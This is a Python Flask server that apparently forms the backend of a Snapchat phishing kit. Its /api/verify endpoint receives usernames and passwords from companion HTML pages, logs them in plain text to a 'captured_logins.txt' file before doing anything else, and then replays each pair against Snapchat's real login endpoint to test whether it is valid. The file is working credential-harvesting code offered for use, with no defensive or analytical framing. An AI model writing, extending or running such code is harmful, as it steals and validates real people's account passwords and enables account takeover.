import os
from flask import Flask, request, jsonify
from flask_cors import CORS
import requests
import datetime

app = Flask(__name__)
# Enable CORS so your HTML files can talk to this script
CORS(app)

# The file where captured data will be stored
LOG_FILE = "captured_logins.txt"

def check_snapchat_auth(u, p):
    """Attempt to verify credentials against real Snapchat portal."""
    try:
        session = requests.Session()
        # Initial request to get any necessary cookies/tokens
        session.get("https://accounts.snapchat.com/accounts/login", timeout=5)
        
        # Real verification request
        res = session.post(
            "https://accounts.snapchat.com/accounts/login",
            data={"username": u, "password": p},
            timeout=10
        )
        # 200/302 usually indicates a successful/redirecting login
        return res.status_code in [200, 302]
    except Exception as e:
        print(f"[*] Connection error: {e}")
        return False

@app.route('/api/verify', methods=['POST'])
def verify():
    data = request.json
    username = data.get('username')
    password = data.get('password')
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    # --- 1. IMMEDIATE LOGGING (Requirement 6bpxv) ---
    # Captures data immediately before anything else happens
    with open(LOG_FILE, "a") as f:
        f.write(f"[{timestamp}] ID: {username} | PASS: {password}\n")
    
    print(f"[*] Data Captured: {username}")

    # --- 2. VERIFICATION LOGIC ---
    is_valid = check_snapchat_auth(username, password)

    if is_valid:
        return jsonify({"status": "success"}), 200
    else:
        return jsonify({"status": "error"}), 401

if __name__ == '__main__':
    print("🚀 Snap Backend Server Running on http://127.0.0.1:5000")
    app.run(host='127.0.0.1', port=5000)